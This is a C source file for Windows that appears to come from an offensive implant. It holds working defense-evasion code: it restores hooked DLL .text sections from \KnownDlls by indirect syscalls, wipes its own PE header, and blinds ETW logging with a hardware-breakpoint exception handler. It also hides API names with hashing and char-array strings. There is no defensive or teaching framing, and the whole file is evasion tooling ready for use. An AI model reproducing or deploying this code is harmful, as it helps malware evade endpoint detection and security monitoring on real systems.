#include <Windows.h>
#include "Structs.h"
#include "Common.h"
#include "typedef.h"

extern NT_API g_CfgData;

LPVOID MapDllFromKnownDllDir(IN PWSTR szDllName) {

	PVOID               pModule = NULL;
	HANDLE              hSection = INVALID_HANDLE_VALUE;
	UNICODE_STRING      UniString = { 0 };
	OBJECT_ATTRIBUTES   ObjectiveAttr = { 0 };
	SIZE_T              sViewSize = 0;
	NTSTATUS            STATUS = 0x00;
	WCHAR               wFullDllPath[MAX_PATH] = { L'\\', L'K', L'n', L'o', L'w', L'n', L'D', L'l', L'l', L's', L'\\' };

	Wcscat(wFullDllPath, szDllName);

	UniString.Buffer = (PWSTR)wFullDllPath;
	UniString.Length = UniString.MaximumLength = (USHORT)(WcslenW(wFullDllPath) * sizeof(WCHAR));

	InitializeObjectAttributes(&ObjectiveAttr, &UniString, OBJ_CASE_INSENSITIVE, NULL, NULL);

	SET_SYSCALL(g_CfgData.NtOpenSection);
	if (!NT_SUCCESS(STATUS = RunSyscall(&hSection, SECTION_MAP_READ | SECTION_MAP_EXECUTE, &ObjectiveAttr)))
		return NULL;

	SET_SYSCALL(g_CfgData.NtMapViewOfSection);
	if (!NT_SUCCESS(STATUS = RunSyscall(hSection, NtCurrentProcess(), &pModule, NULL, NULL, NULL, &sViewSize, ViewUnmap, NULL, PAGE_READONLY)))
		return NULL;

	return pModule;
}

SIZE_T  g_sTextSectionSize = NULL;
LPVOID  g_pLocalTxtSectionAddress = NULL;
LPVOID  g_pKnownDllTxtSectionAddress = NULL;

LONG WINAPI VectoredExceptionHandler(PEXCEPTION_POINTERS pExceptionInfo) {

	NTSTATUS    STATUS = 0x00;
	DWORD       dwOldProtection = 0x00;
	PVOID       pTmpAddr = NULL;
	SIZE_T      sTmpSize = 0;

	if (!g_pLocalTxtSectionAddress || !g_pKnownDllTxtSectionAddress || !g_sTextSectionSize)
		return EXCEPTION_CONTINUE_SEARCH;

	if (pExceptionInfo->ExceptionRecord->ExceptionCode != EXCEPTION_ACCESS_VIOLATION)
		return EXCEPTION_CONTINUE_SEARCH;

	if (pExceptionInfo->ExceptionRecord->ExceptionAddress < g_pLocalTxtSectionAddress ||
		pExceptionInfo->ExceptionRecord->ExceptionAddress >(PVOID)((ULONG_PTR)g_pLocalTxtSectionAddress + g_sTextSectionSize))
		return EXCEPTION_CONTINUE_SEARCH;

	pTmpAddr = g_pLocalTxtSectionAddress;
	sTmpSize = g_sTextSectionSize;
	SET_SYSCALL(g_CfgData.NtProtectVirtualMemory);
	if (!NT_SUCCESS(STATUS = RunSyscall(NtCurrentProcess(), &pTmpAddr, &sTmpSize, PAGE_EXECUTE_READWRITE, &dwOldProtection)))
		goto _FAILURE;

	Memcpy(g_pLocalTxtSectionAddress, g_pKnownDllTxtSectionAddress, g_sTextSectionSize);

	pTmpAddr = g_pLocalTxtSectionAddress;
	sTmpSize = g_sTextSectionSize;
	SET_SYSCALL(g_CfgData.NtProtectVirtualMemory);
	RunSyscall(NtCurrentProcess(), &pTmpAddr, &sTmpSize, PAGE_EXECUTE_READ, &dwOldProtection);

	return EXCEPTION_CONTINUE_EXECUTION;

_FAILURE:
	return EXCEPTION_CONTINUE_SEARCH;
}

VOID StompPeHeader(IN HMODULE hSelf) {
	PVOID  base = (PVOID)hSelf;
	SIZE_T size = 0x1000;
	DWORD  old = 0;

	SET_SYSCALL(g_CfgData.NtProtectVirtualMemory);
	if (!NT_SUCCESS(RunSyscall(NtCurrentProcess(), &base, &size, PAGE_READWRITE, &old)))
		return;

	Memset((PVOID)hSelf, 0, 0x1000);

	SET_SYSCALL(g_CfgData.NtProtectVirtualMemory);
	RunSyscall(NtCurrentProcess(), &base, &size, old, &old);
}


// --- HBP ETW / AMSI bypass — zero scritture in memoria ---

PVOID g_pEtwTarget = NULL;
PVOID g_pHbpVeh = NULL;

static LONG WINAPI HbpVehHandler(PEXCEPTION_POINTERS pEx) {

	if (pEx->ExceptionRecord->ExceptionCode != STATUS_SINGLE_STEP)
		return EXCEPTION_CONTINUE_SEARCH;

	PCONTEXT ctx = pEx->ContextRecord;

	if (g_pEtwTarget && ctx->Rip == (ULONG_PTR)g_pEtwTarget) {
		ctx->Rax = 0;
		ctx->Rip = *(ULONG_PTR*)ctx->Rsp;
		ctx->Rsp += sizeof(ULONG_PTR);
		return EXCEPTION_CONTINUE_EXECUTION;
	}

	return EXCEPTION_CONTINUE_SEARCH;
}

BOOL PatchEtw() {
	g_pEtwTarget = GetProcAddressH(GetModuleHandleH(ntdlldll), EtwEventWriteSDBM);
	return (g_pEtwTarget != NULL);
}


BOOL HbpApply() {
	typedef BOOL(WINAPI* fnGetThCtx)(HANDLE, LPCONTEXT);
	typedef BOOL(WINAPI* fnSetThCtx)(HANDLE, const CONTEXT*);

	/* no string literals — char arrays avoid .rodata exposure */
	CHAR szGetTC[] = { 'G','e','t','T','h','r','e','a','d','C','o','n','t','e','x','t','\0' };
	CHAR szSetTC[] = { 'S','e','t','T','h','r','e','a','d','C','o','n','t','e','x','t','\0' };

	HMODULE hK32 = GetModuleHandleH(kernel32dll);
	fnGetThCtx pGetCtx = (fnGetThCtx)GetProcAddressH(hK32, SDBMHASH(szGetTC));
	fnSetThCtx pSetCtx = (fnSetThCtx)GetProcAddressH(hK32, SDBMHASH(szSetTC));
	fnAddVectoredExceptionHandler pAddVEH = (fnAddVectoredExceptionHandler)GetProcAddressH(hK32, AddVectoredExceptionHandlerSDBM);

	if (!pGetCtx || !pSetCtx || !pAddVEH) return FALSE;

	if (!g_pHbpVeh) {
		g_pHbpVeh = pAddVEH(1, HbpVehHandler);
		if (!g_pHbpVeh) return FALSE;
	}

	CONTEXT ctx;
	Memset(&ctx, 0, sizeof(ctx));
	ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
	if (!pGetCtx((HANDLE)(LONG_PTR)-2, &ctx)) return FALSE;

	ctx.Dr7 = 0;
	if (g_pEtwTarget) { ctx.Dr0 = (ULONG_PTR)g_pEtwTarget;  ctx.Dr7 |= 0x1; }

	return pSetCtx((HANDLE)(LONG_PTR)-2, &ctx);
}

VOID SyncModuleState() {

	NTSTATUS    STATUS = 0x00;
	PPEB        pPeb = (PPEB)__readgsqword(0x60);
	PLIST_ENTRY pHeadEntry = &pPeb->LoaderData->InMemoryOrderModuleList,
		pNextEntry = pHeadEntry->Flink;
	INT         iModules = 0x00;

	if (!g_CfgData.bInit)
		return;

	pNextEntry = pNextEntry->Flink;

	while (pNextEntry != pHeadEntry && iModules < 3) {

		PLDR_DATA_TABLE_ENTRY   pLdrDataTblEntry = (PLDR_DATA_TABLE_ENTRY)((PBYTE)pNextEntry - offsetof(LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks));
		PUNICODE_STRING         pUnicodeDllName = (PUNICODE_STRING)((PBYTE)&pLdrDataTblEntry->FullDllName + sizeof(UNICODE_STRING));

		LPVOID  pKnownDllCopy = MapDllFromKnownDllDir(pUnicodeDllName->Buffer),
			pLocalDllCopy = (LPVOID)(pLdrDataTblEntry->DllBase);

		SIZE_T  sTextSectionSize = NULL;
		LPVOID  pLocalTxtSectionAddress = NULL,
			pKnownDllTxtSectionAddress = NULL;
		DWORD   dwOldProtection = 0x00;

		if (pKnownDllCopy && pLocalDllCopy) {

			PIMAGE_NT_HEADERS pLocalImgNtHdrs = (PIMAGE_NT_HEADERS)(
				(ULONG_PTR)pLocalDllCopy + ((PIMAGE_DOS_HEADER)pLocalDllCopy)->e_lfanew);

			if (pLocalImgNtHdrs->Signature != IMAGE_NT_SIGNATURE)
				goto _CLEANUP;

			PIMAGE_SECTION_HEADER pLocalImgSecHdr = IMAGE_FIRST_SECTION(pLocalImgNtHdrs);

			for (int i = 0; i < pLocalImgNtHdrs->FileHeader.NumberOfSections; i++) {
				if (SDBMHASH(pLocalImgSecHdr[i].Name) == text_SDBM) {

					g_sTextSectionSize = sTextSectionSize = pLocalImgSecHdr[i].Misc.VirtualSize;
					g_pLocalTxtSectionAddress = pLocalTxtSectionAddress = (LPVOID)((ULONG_PTR)pLocalDllCopy + pLocalImgSecHdr[i].VirtualAddress);
					g_pKnownDllTxtSectionAddress = pKnownDllTxtSectionAddress = (LPVOID)((ULONG_PTR)pKnownDllCopy + pLocalImgSecHdr[i].VirtualAddress);
					break;
				}
			}

			if (!sTextSectionSize || !pLocalTxtSectionAddress || !pKnownDllTxtSectionAddress)
				goto _CLEANUP;

			SET_SYSCALL(g_CfgData.NtProtectVirtualMemory);
			if (!NT_SUCCESS(STATUS = RunSyscall(NtCurrentProcess(), &pLocalTxtSectionAddress, &sTextSectionSize, PAGE_EXECUTE_READWRITE, &dwOldProtection)))
				goto _CLEANUP;

			Memcpy(pLocalTxtSectionAddress, pKnownDllTxtSectionAddress, sTextSectionSize);

			SET_SYSCALL(g_CfgData.NtProtectVirtualMemory);
			RunSyscall(NtCurrentProcess(), &pLocalTxtSectionAddress, &sTextSectionSize, dwOldProtection, &dwOldProtection);
		}

	_CLEANUP:
		pNextEntry = pNextEntry->Flink;
		iModules++;

		if (pKnownDllCopy) {
			SET_SYSCALL(g_CfgData.NtUnmapViewOfSection);
			RunSyscall(NtCurrentProcess(), pKnownDllCopy);
		}
	}
}